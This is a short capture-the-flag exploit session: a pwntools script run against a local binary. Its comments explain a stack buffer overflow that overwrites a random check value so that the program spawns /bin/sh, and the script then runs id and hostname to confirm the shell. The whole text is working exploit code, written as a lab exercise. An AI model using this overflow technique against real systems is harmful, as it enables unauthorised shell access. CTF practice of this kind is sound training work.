cd /home/kali/ctf/PWN2
python3 <<'PYEOF'
from pwn import *

context(arch='amd64', os='linux', log_level='debug')
elf = ELF('./pwn')
io = process('./pwn')

# ---- vuln analysis ----
# init() reads 4 bytes from /dev/urandom -> int gift @ rbp-0x4
# main() frame = sub rsp,0xc0
#   read(0, buf1@rbp-0xc0, 0xc0=192)  -> overwrites gift @ offset 0xbc=188
#   read(0, buf2@rbp-0x60, 0x50=80)
#   scanf("%d", &key@rbp-0x64)
#   if (gift == key) system("/bin/sh")
# We control gift by overwriting it through buf1, then supply the same key.

key = 0x12345678            # any int < 2^31, scanf("%d") reads decimal
payload  = b'A' * 188       # buf1[0..187]
payload += p32(key)         # buf1[188..191] -> gift (4-byte LE)
payload += b'B' * 80        # buf2 (passcode) filler
payload += str(key).encode() + b'\n'   # scanf("%d") -> key
io.send(payload)            # one-shot send, avoids read race

# Now inside system("/bin/sh"); verify we have a shell
import time
time.sleep(0.3)
io.sendline(b'echo SHELL_VERIFIED_$((100+37)); id; hostname')
out = io.recvrepeat(3)
print(out)
io.close()
PYEOF
